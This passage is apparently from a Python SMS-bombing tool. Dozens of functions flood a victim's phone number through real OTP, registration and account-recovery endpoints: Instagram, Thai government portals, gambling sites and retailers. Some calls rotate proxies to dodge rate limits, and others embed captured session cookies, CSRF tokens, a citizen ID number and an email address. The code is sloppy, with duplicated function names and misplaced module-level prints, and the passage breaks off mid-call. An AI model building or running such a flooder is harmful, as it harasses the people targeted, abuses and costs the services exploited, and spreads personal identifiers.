    

def api110():
    post("https://ocs-prod-api.makroclick.com/next-ocs-member/user/register",json={"username":phone,"password":"1111a1111A","name":phone,"provinceCode":"74","districtCode":"970","subdistrictCode":"8654","zipcode":"94140","siebelCustomerTypeId":"710","locale":"th_TH"},headers={"user-agent":"Mozilla/5.0 (Linux; Android 11; V2043) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.106 Mobile Safari/537.36"})
    print (f"Send number {phone} | กำลังยิง  ✓")


def api111():
    	post("https://topping.truemoveh.com/api/get_request_otp",data={"mobile_number": phone,
	})
print (f"Ffvim number {phone} | กำลังยิง  ✓")

def api112():
    	requests.post("https://www.instagram.com/accounts/account_recovery_send_ajax/",data=f"email_or_username={phone}&recaptcha_challenge_field=",headers={"Content-Type":"application/x-www-form-urlencoded","X-Requested-With":"XMLHttpRequest","User-Agent":"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/80.0.3987.116 Safari/537.36","x-csrftoken": "EKIzZefCrMss0ypkr2VjEWZ1I7uvJ9BD"}).json
print (f"Ffvim number {phone} | กำลังยิง  ✓")

def ffvim1():
    	requests.post("https://unacademy.com/api/v3/user/user_check/",json={"phone":phone,"country_code":"TH"},headers={}).json()
print (f"Ffvim number {phone} | กำลังยิง ✓")

def api113():
    	requests.post("https://ep789bet.net/auth/send_otp", data={"phone":phone})
print (f"ffvim number {phone} | กำลังยิง  ✓")

def api115():
    	requests.post("https://www.instagram.com/accounts/account_recovery_send_ajax/",data=f"email_or_username={phone}&recaptcha_challenge_field=",headers={"Content-Type":"application/x-www-form-urlencoded","X-Requested-With":"XMLHttpRequest","User-Agent":"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/80.0.3987.116 Safari/537.36","x-csrftoken": "EKIzZefCrMss0ypkr2VjEWZ1I7uvJ9BD"}).json
print (f"ffvim number {phone} | กำลังยิง  ✓")

def api116():
    	requests.post("http://b226.com/x/code", data={f"phone":phone})
print (f"ffvim number {phone} | กำลังยิง  ✓")

def api117():
    	requests.post("https://www.msport1688.com/auth/send_otp", data={"phone":phone})
print (f"ffvim number {phone} | กำลังยิง  ✓")

def api118():
    	requests.get("https://m.redbus.id/api/getOtp?number="+phone[1:]+"&cc=66&whatsAppOpted=true",headers={"traceparent": "00-7d1f9d70ec75d3fb488d8eb2168f2731-6b243a298da767e5-01","user-agent": "Mozilla/5.0 (Linux; Android 10; Redmi 8A) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/94.0.4606.85 Mobile Safari/537.36"}).text
print (f"ffvim number {phone} | กำลังยิง  ✓")

def api119():
    	requests.post('https://www.sso.go.th/wpr/MEM/terminal/ajax_send_otp',headers = {"User-Agent": "Mozilla/5.0 (Linux; Android 10; Redmi 8A) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/94.0.4606.85 Mobile Safari/537.36","Content-Type": "application/x-www-form-urlencoded; charset=UTF-8","X-Requested-With": "XMLHttpRequest","Cookie": "sso_local_storeci_sessions=KHj9a18RowgHYWbh71T2%2FDFAcuC2%2FQaJkguD3MQ1eh%2FlwrUXvpAjJgrm6QKAja4oe7rglht%2BzO6oqblJ4EMJF4pqnY%2BGtR%2F0RzIFGN0Suh1DJVRCMPpP8QtZsF5yDyw6ibCMf2HXs95LvAMi7KUkIeaWkSahmh5f%2F3%2FqcOQ2OW5yakrMGA1mJ5upBZiUdEYNmxUAljcqrg7P3L%2BGAXxxC2u1bO09Oz4qf4ZV9ShO0gz5p5CbkE7VxIq1KUrEavn9Y%2BarQmsh1qIIc51uvCev1U1uyXfC%2F9U7uRl7x%2FVYZYT2pkLd3Q7qnZoSNBL8y9wge8Lt7grySdVLFhw9HB68dTSiOm1K04QhdrprI7EsTLWDHTgYmgyTQDuz63YjHsH5MUVanlfBISU1WXmRTXMKbUjlcl0LPPYUR9KWzrVL7sXcrCX%2FfUwLJIU%2F7MTtDYUx39y1CAREM%2F8dw7AEjcJAOA%3D%3D684b65b9b9dc33a3380c5b121b6c2b3ecb6f1bec; PHPSESSID=1s2rdo0664qpg4oteil3hhn3v2; TS01ac2b25=01584aa399fbfcc6474d383fdc1405e05eaa529fa33e596e5189664eb7dfefe57b927d8801ad40fba49f0adec4ce717dd5eabf08d7080e2b85f34368a92a47e71ef07861a287c40da15c0688649509d7f97eb2c293; _ga=GA1.3.1824294570.1636876684; _gid=GA1.3.1832635291.1636876684"},data=f"dCard=1358231116147&Mobile={phone}&password=098098Az&repassword=098098Az&perPrefix=Mr.&cn=Dhdhhs&sn=Vssbsh&perBirthday=5&perBirthmonth=5&perBirthyear=2545&Email=nickytom5879%40gmail.com&otp_type=OTP&otpvalue=&messageId=REGISTER")
print (f"ffvim number {phone} | กำลังยิง  ✓")

def api120():
    post("https://www.carsome.co.th/website/login/sendSMS",json={"username":phone,"optType":0})
    print (f"ffvim number {phone} | กำลังยิง ✓")

def api121(phone):
     da = datetime.datetime.now()
     ok = da.strftime("%H:%M:%S")
     r = requests.post(
    "https://davyjones.mrwed.cloud/customer/register/get-otp",
    headers={
      "accept":
      "application/json, text/plain, */*",
      "content-type":
      "application/json",
      "user-agent":
      "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/106.0.0.0 Safari/537.36"
    },
    json={
      "countryCode": "TH",
      "phoneNumber": phone
    },
    proxies={'http': 'http://' + random.choice(s)})
if r.status_code == 200 or r.status_code == 201:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[32mRequest Success | {r.status_code}"
    )
else:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[31mRequest False   | {r.status_code}"
    )
print (f"ffvim number {phone} | กำลังยิง ✓")

def api122    (phone):
  da = datetime.datetime.now()
  ok = da.strftime("%H:%M:%S")
  r = requests.post(
    "https://www.kaitorasap.co.th/api/index.php/send-otp-login/",
    headers={
      "Accept":
      "application/json, text/javascript, */*; q=0.01",
      "Content-Type":
      "application/x-www-form-urlencoded; charset=UTF-8",
      "X-Requested-With":
      "XMLHttpRequest",
      "User-Agent":
      "Mozilla/5.0 (Linux; Android 5.1.1; A37f) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/95.0.4638.74 Mobile Safari/537.36",
      "Cookie":
      "PHPSESSID=080ugg4928ulkhj6kaggiqkvd1; _ga=GA1.3.1856390916.1657557339; _gid=GA1.3.1103002458.1657557339; _gat_gtag_UA_141105037_1=1; G_ENABLED_IDPS=google"
    },
    data=f"phone_number={phone}&lag=",
    proxies={'http': 'http://' + random.choice(s)})
  if r.status_code == 200 or r.status_code == 201:
    print(f"ยิงไปที่ {phone} สำเร็จ")

def api123(phone):
    requests.post(
        "https://www.wj2-7.com/wps/verification/sms/register",
        headers={
            "accept": "application/json, text/plain, */*",
            "content-type": "application/json",
            "device": "web",
            "language": "EN",
            "merchant": "wjtwothbf2",
            "origin": "https://www.wj2-7.com",
            "referer": "https://www.wj2-7.com/",
            "user-agent": "Mozilla/5.0"
        },
        json={"countryDialingCode": "66", "mobileNo": phone}
    )

def api124(phone):
    payload = {
        "phone_number": phone,
        "register_type": "",
        "type_otp": "register"
    }

    headers = {
        "accept": "application/json, text/plain, */*",
        "accept-encoding": "gzip, deflate, br, zstd",
        "accept-language": "en-US,en;q=0.9",
        "content-type": "application/json",
        "origin": "https://gamebitcoin88in.com",
        "priority": "u=1, i",
        "referer": "https://gamebitcoin88in.com/register/",
        "sec-ch-ua": '"Chromium";v="134", "Not:A-Brand";v="24", "Google Chrome";v="134"',
        "sec-ch-ua-mobile": "?0",
        "sec-ch-ua-platform": '"Windows"',
        "sec-fetch-dest": "empty",
        "sec-fetch-mode": "cors",
        "sec-fetch-site": "same-origin",
        "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/134.0.0.0 Safari/537.36"
    }

    url = "https://gamebitcoin88in.com/api/otp?lang=th"

    response = requests.post(url, json=payload, headers=headers)

    print("Status Code:", response.status_code)
    try:
        print("Response:", response.json())
    except Exception:
        print("Raw Response:", response.text)

def api125(phone):
    calling_phone = "+66" + phone.lstrip("0")

    payload = {
        "phone": phone,
        "callingCode": "+66",
        "callingPhone": calling_phone,
        "currency": "THB",
        "type": "register"
    }

    headers = {
        "accept": "application/json",
        "accept-encoding": "gzip, deflate, br, zstd",
        "accept-language": "th-TH,th;q=0.9,en;q=0.8",
        "content-type": "application/json",
        "lang": "th-TH",
        "origin": "https://mc8.bet",
        "priority": "u=1, i",
        "referer": "https://mc8.bet/",
        "sec-ch-ua": '"Chromium";v="134", "Not:A-Brand";v="24", "Google Chrome";v="134"',
        "sec-ch-ua-mobile": "?1",
        "sec-ch-ua-platform": '"Android"',
        "sec-fetch-dest": "empty",
        "sec-fetch-mode": "cors",
        "sec-fetch-site": "cross-site",
        "user-agent": "Mozilla/5.0 (Linux; Android 6.0; Nexus 5 Build/MRA58N) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/134.0.0.0 Mobile Safari/537.36",
        "x-signature": "d70ae294c5ce373a243706c63c4e881c8498b5ee860e3320d20a6b0703783a53ec60eb4902664e587a0bd9d6751e7d38"
    }

    response = requests.post("https://global-api.8pxl.io/api/auth/v2/sendOtp", headers=headers, json=payload)

    print("Status Code:", response.status_code)
    try:
        print("Response:", response.json())
    except Exception:
        print("Raw Response:", response.text)

def api126():
        try:
            r = session.post("https://fullslotpg.fufuslg.com/api/otp", data={"telefon_number": phone, "registrera_typ": ""}, headers={"User-Agent": useragent})
        except requests.exceptions.RequestException:
            pass

def api127():
        try:
            r = session.post(f"https://club.b2s.co.th/th/ajax-api-t1c-otp-generate.php?mobileNumber={phone}")
        except requests.exceptions.RequestException:
            pass

def api128():
        try:
            r = requests.get(f"https://api.cyber-safe.cloud/api/spamsms/cbacb14dc5/{phone}/1")
        except requests.exceptions.RequestException:
            pass

def api129():
        try:
            r = session.post("https://nocnoc.com/authentication-service/user/OTP?b-uid=1.0.661", headers={"User-Agent": useragent}, json={"lang":"th","userType":"BUYER","locale":"th","orgIdfier":"scg","phone": f"+66{phone[1:]}","type":"signup","otpTemplate":"buyer_signup_otp_message","userParams":{"buyerName": "dec"}})
            r = session.post("https://www.carsome.co.th/website/login/sendSMS", json={"username":phone,"optType":0})
        except:pass

def api130():
        try:
            r = session.post("https://api-customer.lotuss.com/clubcard-bff/v1/customers/otp", data={"mobile_phone_no":phone})
        except requests.exceptions.RequestException:
            pass



def api132():
        url = "https://pygw.csne.co.th/api/gateway/truewalletRequestOtp"
        data = {
         "transactionId": "b05a66a7e9d0930cbda4d78b351ea6f7",
         "phone": phone
        }
        headers = {
         "Content-Type": "application/x-www-form-urlencoded; charset=UTF-8",
         "User-Agent": useragent,
         "Cookie": "pygw_csne_coth=91207b7404b2c71edd9db8c43c6d18c23949f5ea"
        }

        try:
           r = session.post(url, data=data, headers=headers)
           if r.status_code != 200:
            pass  
        except requests.exceptions.RequestException:
            pass

def api133():
        try:

            url = "https://api-sso.ch3plus.com/user/request-otp"
            data = {
                "tel": phone,
                "type": "login"
            }
            headers = {
                "Content-Type": "application/json",
                "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/94.0.4606.61 Safari/537.36"
            }
            response = requests.post(url, json=data, headers=headers)
            if response.status_code != 200:
                pass  
        except requests.exceptions.RequestException:
            pass

def api135():
        try:
            r = session.post(f"https://graph.firster.com/graphql",headers={"User-Agent": useragent}, json={"operationName": "sendOtp","variables": {"input": {"mobileNumber": phone[1:],"phoneCode": "THA-66"}},"query": "mutation sendOtp($input: SendOTPInput!) {\n  sendOTPRegister(input: $input) {\n    token\n    otpReference\n    expirationOn\n    __typename\n  }\n}\n"})
        except requests.exceptions.RequestException:
            pass
            
def api134():
        try:
            headers={
            "organizationcode": "lifestyle",
            "content-type": "application/json"
            }
            json = {"operationName":"sendOtp","variables":{"input":{"mobileNumber": phone,"phoneCode":"THA-66"}},"query":"mutation sendOtp($input: SendOTPInput!) {\n  sendOTPRegister(input: $input) {\n    token\n    otpReference\n    expirationOn\n    __typename\n  }\n}\n"}
            r = session.post("https://graph.firster.com/graphql",headers=headers ,json=json)
        except requests.exceptions.RequestException:
            pass

def api135(phone):
    requests.post(
        "https://login1.miikwaamsuk.com/user/phone_verify",
        headers={
            "accept": "application/json, text/plain, */*",
            "content-type": "application/json;charset=UTF-8",
            "origin": "https://t.phiphi99.com",
            "referer": "https://t.phiphi99.com/",
            "user-agent": "Mozilla/5.0"
        },
        json={"phone_num": phone, "app_id": "2602"}
    )

def api136(phone):
    payload = {
        "countryDialingCode": "66",
        "mobileNo": phone
    }

    headers = {
        "accept": "application/json, text/plain, */*",
        "accept-encoding": "gzip, deflate, br, zstd",
        "accept-language": "en-US,en;q=0.9",
        "content-type": "application/json",
        "device": "web",
        "language": "EN",
        "merchant": "wjtwothbf2",
        "origin": "https://www.wj2-7.com",
        "referer": "https://www.wj2-7.com/",
        "sec-ch-ua": '"Chromium";v="134", "Not:A-Brand";v="24", "Google Chrome";v="134"',
        "sec-ch-ua-mobile": "?0",
        "sec-ch-ua-platform": '"Windows"',
        "sec-fetch-dest": "empty",
        "sec-fetch-mode": "cors",
        "sec-fetch-site": "same-origin",
        "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/134.0.0.0 Safari/537.36"
    }

    url = "https://www.wj2-7.com/wps/verification/sms/register"

    response = requests.post(url, json=payload, headers=headers)

    print("Status Code:", response.status_code)
    try:
        print("Response:", response.json())
    except Exception:
        print("Raw Response:", response.text)

def api137():
        try:
            response = requests.post("https://api.thaisme.one/smegp/register/request-otp",json={"MOBILE":phone})
            print(f"{Fore.BLUE}Sender SMS{Fore.RESET}{Fore.GREEN}:{Fore.RESET}{Fore.RED} {phone[:5]}*****{Fore.RESET}")
        except:pass

def api138():
        try:
            requests.post("https://api.ulive.youpik.com/api-base/sms/sendCode",data=f"phone={phone}&type=1",headers={"content-type":"application/x-www-form-urlencoded;charset=UTF-8","user-agent":"Mozilla/5.0 (Linux; Android 10; M2006C3LG) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/100.0.4896.127 Mobile Safari/537.36"})
            print(f"{Fore.BLUE}Sender SMS{Fore.RESET}{Fore.GREEN}:{Fore.RESET}{Fore.RED} {phone[:5]}*****{Fore.RESET}")
        except:pass

def api140():
        try:
            requests.post("https://api.freshket.co/baseApi/Users/RequestOtp",headers={"User-Agent": "Mozilla/5.0 (Linux; Android 5.1.1; A37f) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/95.0.4638.74 Mobile Safari/537.36","Content-Type": "application/json;charset=UTF-8"},json={"isDev":"false","language":"th","phone":f"+66{phone[1:]}"})
            print(f"{Fore.BLUE}Sender SMS{Fore.RESET}{Fore.GREEN}:{Fore.RESET}{Fore.RED} {phone[:5]}*****{Fore.RESET}")
        except:pass

 

def api141():
        try:
            requests.post("https://vaccine.trueid.net/vacc-verify/api/getotp",json={"msisdn":f"{phone}","function":"enroll"})
            print(f"{Fore.BLUE}Sender SMS{Fore.RESET}{Fore.GREEN}:{Fore.RESET}{Fore.RED} {phone[:5]}*****{Fore.RESET}")
        except:pass

def api141():
        try:
            requests.post("https://lb-api.fox83-sy.xyz/api/otp/register",json={"applicant":f"{phone}","serviceName":"fox888.com"})
            print(f"{Fore.BLUE}Sender SMS{Fore.RESET}{Fore.GREEN}:{Fore.RESET}{Fore.RED} {phone[:5]}*****{Fore.RESET}")
        except:pass

def api142():
        try:
            requests.post("https://mapi.dung919.com/api/otp/register",json={"applicant":f"{phone}","serviceName":"dung919.com"})
            print(f"{Fore.BLUE}Sender SMS{Fore.RESET}{Fore.GREEN}:{Fore.RESET}{Fore.RED} {phone[:5]}*****{Fore.RESET}")
        except:pass

def api143():
        try:
            requests.post("https://ezregis01.com/_ajax_/register/request-otp",json={"phoneNumber":f"{phone}","affSign":"e1af462f54b57749cb61e4ac010fd0ee"})
            print(f"{Fore.BLUE}Sender SMS{Fore.RESET}{Fore.GREEN}:{Fore.RESET}{Fore.RED} {phone[:5]}*****{Fore.RESET}")
        except:pass

def kf():
        try:
            requests.post("https://api.set.or.th/api/otp/request",json={"type":"REGISTRATION","refID":"e865e7a6-e8c7-4adc-a204-90e5bca90ce0","channel":"MOBILE"})
            print(f"{Fore.BLUE}Sender SMS{Fore.RESET}{Fore.GREEN}:{Fore.RESET}{Fore.RED} {phone[:5]}*****{Fore.RESET}")
        except:pass

def api145():
        try:
            requests.post(f"https://graph.firster.com/graphql",headers=ha,json={"operationName": "sendOtp","variables": {"input": {"mobileNumber": phone[1:],"phoneCode": "THA-66"}},"query": "mutation sendOtp($input: SendOTPInput!) {\n  sendOTPRegister(input: $input) {\n    token\n    otpReference\n    expirationOn\n    __typename\n  }\n}\n"})
            print(f"{Fore.BLUE}Sender SMS{Fore.RESET}{Fore.GREEN}:{Fore.RESET}{Fore.RED} {phone[:5]}*****{Fore.RESET}")
        except:pass

def nektri(phone):
    requests.post(
        "https://www.fkthai.com/wps/verification/sms/register",
        headers={
            "accept": "application/json, text/plain, */*",
            "content-type": "application/json",
            "cookie": "SHELL_deviceId=616e1728-3ee6-4d62-bd9a-65ead07155ea; vl-cid=wqgh2hpl0b8430p63f156103",
            "language": "EN",
            "merchant": "fk9thbf2",
            "moduleid": "REGMOBVERF3",
            "origin": "https://www.fkthai.com",
            "referer": "https://www.fkthai.com/m/register?affiliateCode=ezads01&cid=wqgh2hpl0b8430p63f156103",
            "user-agent": "Mozilla/5.0"
        },
        json={"mobileNo": phone, "countryDialingCode": "66"}
    )

def e():
  requests.post("https://api.myfave.com/api/fave/v3/auth", headers={"client_id": "dd7a668f74f1479aad9a653412248b62"},json={"phone": "66" + phone})

def api146():
    send = Session()
    send.headers.update({"User-Agent" : "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/95.0.4638.54 Safari/537.36 Edg/95.0.1020.38","Content-Type" : "application/x-www-form-urlencoded","Accept" : "text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9"})
    snd = send.post("https://ok.ru/dk?cmd=AnonymRegistrationEnterPhone&st.cmd=anonymRegistrationEnterPhone",data=f"st.r.phone=+66{phone[1:]}")
    sed = send.post("https://ok.ru/dk?cmd=AnonymRegistrationAcceptCallUI&st.cmd=anonymRegistrationAcceptCallUI",data="st.r.fieldAcceptCallUIButton=Call")

def api147():
  head = {
      "Host": "icq.com",
      "Connection": "keep-alive",
      "Accept": "application/json, text/javascript, */*; q=0.01",
      "Content-Type": "application/x-www-form-urlencoded; charset=UTF-8",
      "X-Requested-With": "XMLHttpRequest",
      "sec-ch-ua-mobile": "?1",
      "User-Agent": "Mozilla/5.0 (Linux; Android 5.1.1; A37f) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/95.0.4638.74 Mobile Safari/537.36",
      "sec-ch-ua-platform": "Android",
      "Sec-Fetch-Site": "same-origin",
      "Sec-Fetch-Mode": "cors",
      "Sec-Fetch-Dest": "empty",
      "Referer": "https://icq.com/login/",
      "Cookie": "_ga=GA1.2.1621707397.1646539138; _gid=GA1.2.297898894.1646539138; tmr_lvid=9e111ca0bdfa20ce32ecfc30164fe745; tmr_lvidTS=1646539138109; tmr_detect=0%7C1646539140922; tmr_reqNum=3; user_tracking=34f0c4af712c38eccf984ee9db9fe62b; _gat=1; mr1lad=622451c76dc2ce79-300-300-"
      }
  requests.post("https://icq.com/smscode/login/ru",headers=head,data=f"msisdn=66{phone[1:]}")

def api148():
  headers = {
      "content-type": "application/x-www-form-urlencoded",
      "user-agent": "Mozilla/5.0 (Linux; Android 5.1.1; A37f) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/95.0.4638.74 Mobile Safari/537.36",
      "referer": "https://www.wongnai.com/guest2?_f=signUp&guest_signup_type=phone",
      "cookie": "_gcl_au=1.1.1123274548.1637746846"
      }
  requests.post("https://www.wongnai.com/_api/guest.json?_v=6.054&locale=th&_a=phoneLogIn",headers=headers,data=f"phoneno={phone}&retrycount=0")

def api149():
  requests.post("https://apiv3.slot999ss.com/front/api/register/set/OTP",data=f"phone={phone}",headers={"content-type": "application/x-www-form-urlencoded;charset=UTF-8","user-agent": "Mozilla/5.0 (Linux; Android 5.1.1; A37f) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/95.0.4638.74 Mobile Safari/537.36"})

def api150():
    requests.post("https://srfng.ais.co.th/login/sendOneTimePW", data=f"msisdn=66{phone[1:]}&serviceId=AISPlay&accountType=all&otpChannel=sms",headers={"User-Agent": useragent,"Content-Type": "application/x-www-form-urlencoded; charset=UTF-8", "authorization": f'''Bearer {search("""<input type="hidden" id='token' value="(.*)">""", ReqTOKEN).group(1)}'''})

def api151():
  requests.post("https://www.vegas77slots.com/auth/send_otp",data=f"phone={phone}&otp=&password=&bank=&bank_number=&full_name=&ref=21076",headers={"content-type": "application/x-www-form-urlencoded","user-agent": "Mozilla/5.0 (Linux; Android 5.1.1; A37f) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/95.0.4638.74 Mobile Safari/537.36","cookie": "vegas77slots=pj5kj4ovnk2fao1sbaid2eb76l1iak7b"})

def api152():
  requests.get("https://findclone.ru/register?phone=+   66"+phone)

def api153():
  requests.post("https://service-api.auto1.co.th/w/user/request-otp-on-register",json={"ConsentFlag":"true","AcceptPolicy":"true","Tel":phone,"OTPId":"","OTP1":"","OTP2":"","OTP3":"","OTP4":"","OTP5":"","OTP6":"","Email":"","Pin1":"","Pin2":"","Pin3":"","Pin4":"","Pin5":"","Pin6":"","PinConfirm1":"","PinConfirm2":"","PinConfirm3":"","PinConfirm4":"","PinConfirm5":"","PinConfirm6":"","FirstName":"","LastName":""},headers={"user-agent": "Mozilla/5.0 (Linux; Android 5.1.1; A37f) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/95.0.4638.74 Mobile Safari/537.36"})

def api154():
  requests.post("https://api.cashmarket-th.com/app/userinfo/send/smsCode", json={"baseParams":{"platformId":"android","deviceType":"h5","deviceIdKh":"20220118121149smyjjs57jxtqbwkuu74y0vd6p5yzhrmp86872f73364d46d3bf9446ddd583ef61ee8fafe504bab46ec267ca96a99281d6rreqhrlgsg4p3srgv1i5s4pp8u9la6gf1","termSysVersion":"5.1.1","termModel":"A37f","brand":"","termId":"null","appType":"6","appVersion":"2.0.0","pValue":"","position":{"lon":"null","lat":"null"},"bizType":"0000","appName":"Cash Market","packageName":"com.cashmarketth.h5","screenResolution":"720,1280"},"clientTypeFlag":"h5","token":"","phoneNumber":"","timestamp":"1642479101529","bizParams":{"phoneNum":phone,"code":"null","type":200,"channelCode":"hJ071"}})

def api155():
  requests.post("https://www.monomax.me/api/v2/signup/telno",json ={"password":"12345678+","telno": phone})

def api156():
  head = {
  "content-type": "application/json",
  "accept": "*/*",
  "user-agent": "Mozilla/5.0 (Linux; Android 10; M2006C3LG) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/99.0.4844.73 Mobile Safari/537.36",
  "referer": "https://salehere.co.th/",
  "cookie": "_fbp=fb.2.1648385201793.1379988974;_gid=GA1.3.1234211865.1648385203;_gat_UA-118968627-9=1;__utma=195884718.1573510301.1648385203.1648385203.1648385203.1;__utmc=195884718;__utmz=195884718.1648385203.1.1.utmcsr=google|utmccn=(organic)|utmcmd=organic|utmctr=(not%20provided);__utmt_%5Bobject%20Object%5D=1;G_ENABLED_IDPS=google;__utmb=195884718.2.10.1648385203;_ga_TQ163J47DR=GS1.1.1648385205.1.0.1648385205.0;_ga=GA1.1.1573510301.1648385203"
      }
  requests.post("https://api.salehere.co.th/graphql",headers=head,json={"operationName":"sendUserOTPV2","variables":{"tel":phone,"token":""},"extensions":{"persistedQuery":{"version":1,"sha256Hash":"acecc9495b3613d3f076c1588fc5c2fd6fc90dad9a7eaa65f3cef86da88fe68d"}}})

def api145(phone):
    headers = {
        "accept": "application/json, text/plain, */*",
        "accept-encoding": "gzip, deflate, br, zstd",
        "accept-language": "en-US,en;q=0.9",
        "content-type": "application/json;charset=UTF-8",
        "origin": "https://t.phiphi99.com",
        "referer": "https://t.phiphi99.com/",
        "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/134.0.0.0 Safari/537.36"
    }
    requests.post(
        "https://login1.miikwaamsuk.com/user/phone_verify",
        headers=headers,
        json={"phone_num": phone, "app_id": "2602"}
    )

def api157():
    try:
      response = requests.post(
        'https://rapidapi.com/blaazetech/api/spam-caller-check/',
        json={
          "phonenumber": phone,
          "language": "th"
        },
        headers=header)
      print(
        f"{Fore.BLUE}Sender SMS{Fore.RESET}{Fore.GREEN}:{Fore.RESET}{Fore.RED} {phone[:5]}*****{Fore.RESET}"
      )
    except:
      pass

    try:
      head = {
        "Host":
        "accounts.egov.go.th",
        "content-length":
        "78",
        "sec-ch-ua-mobile":
        "?1",
        "x-requested-with":
        "XMLHttpRequest",
        "user-agent":
        "Mozilla/5.0 (Linux; Android 5.1.1; A37f) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/95.0.4638.74 Mobile Safari/537.36",
        "content-type":
        "application/json; charset=UTF-8",
        "accept":
        "application/json, text/javascript, */*; q=0.01",
        "sec-ch-ua-platform":
        "Android",
        "origin":
        "https://accounts.egov.go.th",
        "sec-fetch-site":
        "same-origin",
        "sec-fetch-mode":
        "cors",
        "sec-fetch-dest":
        "empty",
        "referer":
        "https://accounts.egov.go.th/Citizen/Account/RegisterAccount",
        "cookie":
        "__RequestVerificationToken=6H57gfKfbhVkpjPnm9FafDu2B8CAnuHPSEIom-T4em8-huQsr4DQN5BJlxxzMLGYqvG4EVEbBlOYokDKT8ooEB3vA0g1;ASP.NET_SessionId=x0tlpu21nmrnrasnjsgamivz;userInfo=TransactionId=f28ef0a2-23ff-4abd-b9e6-fdfc271298ea&CitizenId=1104200197909"
      }
      response = requests.post(
        "https://accounts.egov.go.th/Citizen/Account/MobileRegisterJson",
        headers=head,
        json={
          "Mobile": f"{phone}",
          "TransactionId": "f28ef0a2-23ff-4abd-b9e6-fdfc271298ea"
        })
      print(
        f"{Fore.BLUE}Sender SMS{Fore.RESET}{Fore.GREEN}:{Fore.RESET}{Fore.RED} {phone[:5]}*****{Fore.RESET}"
      )
    except:
      pass

def api158():
    try:
      response = requests.post(
        "https://tdhw.treasury.go.th/TD-Vote/api/otp/request",
        json={
          "ID_CARD": "1104200197909",
          "TEL": f"{phone}",
          "OTP_TYPE": "OTP_TEST"
        })
      print(
        f"{Fore.BLUE}Sender SMS{Fore.RESET}{Fore.GREEN}:{Fore.RESET}{Fore.RED} {phone[:5]}*****{Fore.RESET}"
      )
    except:
      pass

def api159():
    try:
      requests.post(
        "https://ufaclub99.com/member/Register/Request_OTP",
        headers={
          "accept": "*/*",
          "content-type": "application/x-www-form-urlencoded; charset=UTF-8",
          "x-requested-with": "XMLHttpRequest",
          "user-agent":
          "Mozilla/5.0 (Linux; Android 10; M2006C3LG) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/99.0.4844.88 Mobile Safari/537.36",
          "origin": "https://ufaclub99.com",
          "referer": "https://ufaclub99.com/member/register",
          "cookie": "ci_session=re834geqv85ugp62u6v88i9n15ub5qin"
        },
        data=f"phonetxt={phone}")
      print(
        f"{Fore.BLUE}Sender SMS{Fore.RESET}{Fore.GREEN}:{Fore.RESET}{Fore.RED} {phone[:5]}*****{Fore.RESET}"
      )
    except:
      pass

def api160():
    try:
      requests.post(
        "https://aff.ufaclub24.org/pin.php",
        headers={
          "origin":
          "https://aff.ufaclub24.org",
          "content-type":
          "application/x-www-form-urlencoded",
          "user-agent":
          "Mozilla/5.0 (Linux; Android 10; M2006C3LG) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/99.0.4844.88 Mobile Safari/537.36",
          "accept":
          "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9",
          "referer":
          "https://aff.ufaclub24.org/phoneregis.php?invitekey=41bfd20a38bb1b0bec75acf0845530a7",
          "cookie":
          "PHPSESSID=n6da80gl0j6u7ob1ltlseb5m6p;_ga=GA1.2.18658305.1649308092;_gid=GA1.2.1210153607.1649308092;_gat_gtag_UA_155192447_2=1"
        },
        data=f"invitekey=41bfd20a38bb1b0bec75acf0845530a7&txtTel={phone}")
      print(
        f"{Fore.BLUE}Sender SMS{Fore.RESET}{Fore.GREEN}:{Fore.RESET}{Fore.RED} {phone[:5]}*****{Fore.RESET}"
      )
    except:
      pass

def api161():
    try:
      requests.post(
        "https://gamingnation.dtac.co.th/api/otp/request",
        json={
          "template":
          "register",
          "phone_no":
          phone,
          "token":
